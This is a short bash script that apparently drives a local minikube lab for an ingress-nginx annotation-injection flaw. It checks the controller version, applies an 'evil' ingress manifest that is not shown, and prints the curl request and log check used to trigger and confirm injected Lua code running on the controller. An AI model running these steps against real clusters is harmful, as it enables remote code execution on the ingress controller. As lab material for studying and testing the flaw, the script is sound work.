#!/usr/bin/env bash
echo "=== Ingress Nginx Annotation Injection ==="
echo ""
echo "--- Prerequisites ---"
echo "minikube addons enable ingress"
echo ""
echo "--- Step 1: Check ingress-nginx version ---"
kubectl -n ingress-nginx get deploy ingress-nginx-controller \
  -o jsonpath='{.spec.template.spec.containers[0].image}' 2>/dev/null
echo ""
echo "VULNERABLE if < 1.9.5"
echo ""
echo "--- Step 2: Deploy backend service ---"
kubectl apply -f demo-service.yaml
echo ""
echo "--- Step 3: Deploy evil ingress ---"
kubectl apply -f evil-ingress.yaml
echo ""
echo "--- Step 4: Trigger the Lua code ---"
INGRESS_IP=$(minikube ip)
echo "curl -H 'Host: test.example.com' http://$INGRESS_IP/"
echo ""
echo "--- Step 5: Check controller logs for RCE output ---"
echo "kubectl -n ingress-nginx logs deploy/ingress-nginx-controller | tail -10"
